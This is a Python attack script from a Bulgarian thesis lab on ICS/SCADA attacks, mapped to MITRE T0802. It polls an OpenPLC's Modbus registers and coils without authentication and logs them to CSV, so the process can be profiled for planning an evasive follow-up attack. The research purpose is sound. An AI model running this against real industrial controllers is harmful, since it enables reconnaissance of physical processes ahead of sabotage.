#!/usr/bin/env python3
"""
Атака 5 — Автоматизирано събиране на данни (T0802 Automated Collection)
Тактика: TA0100 Collection.

Дипломна работа: "Симулиране и анализ на кибератаки срещу ICS/SCADA системи".
Изпълнение САМО в изолираната лабораторна мрежа върху собствения стенд.

Механизъм: нападателят се свързва директно към PLC-то като легитимен Modbus
клиент (Modbus няма автентикация) и чете всички регистри в цикъл. Пасивно,
не променя нищо, но за минути изгражда пълен профил на процеса — достатъчен
за реконструкция на логиката, идентификация на алармените прагове и
проектиране на прецизна, избягваща детекция атака.

Цел: 192.168.10.10:502 (OpenPLC)

Стартиране:  python3 attack5_collect.py
Спиране:     Ctrl+C  (CSV файлът се запазва)
"""

from pymodbus.client import ModbusTcpClient
from datetime import datetime
import csv
import time

TARGET = "192.168.10.10"
PORT   = 502
UNIT   = 1
CSV_FILE = "process_profile.csv"
INTERVAL = 1.0   # секунди между четенията

client = ModbusTcpClient(TARGET, port=PORT, timeout=3)

def to_signed(v):
    return v - 65536 if v >= 32768 else v

if not client.connect():
    print(f"[-] Не мога да се свържа с {TARGET}:{PORT}")
    raise SystemExit

print(f"[+] Свързан към {TARGET}:{PORT} без автентикация")
print(f"[+] Събирам профил на процеса -> {CSV_FILE}  (Ctrl+C за спиране)")

count = 0
with open(CSV_FILE, "w", newline="") as f:
    writer = csv.writer(f)
    writer.writerow(["timestamp",
                     "tank_level", "temperature_x10", "humidity_x10",
                     "pump_relay", "green_led", "red_led"])
    try:
        while True:
            rr = client.read_holding_registers(0, count=10, device_id=UNIT)
            rc = client.read_coils(0, count=8, device_id=UNIT)
            if rr.isError() or rc.isError():
                print("[!] Грешка при четене, пропускам цикъл")
                time.sleep(INTERVAL); continue

            regs = rr.registers
            coils = rc.bits
            ts = datetime.now().isoformat()

            tank = regs[0]
            temp = to_signed(regs[1])
            hum  = regs[2]
            pump, green, red = int(coils[0]), int(coils[1]), int(coils[2])

            writer.writerow([ts, tank, temp, hum, pump, green, red])
            f.flush()
            count += 1
            print(f"[{count:4d}] level={tank:3d}%  temp={temp/10:4.1f}C  "
                  f"hum={hum/10:4.1f}%  pump={pump} green={green} red={red}")
            time.sleep(INTERVAL)
    except KeyboardInterrupt:
        print(f"\n[+] Спряно. Събрани {count} точки в {CSV_FILE}")
    finally:
        client.close()
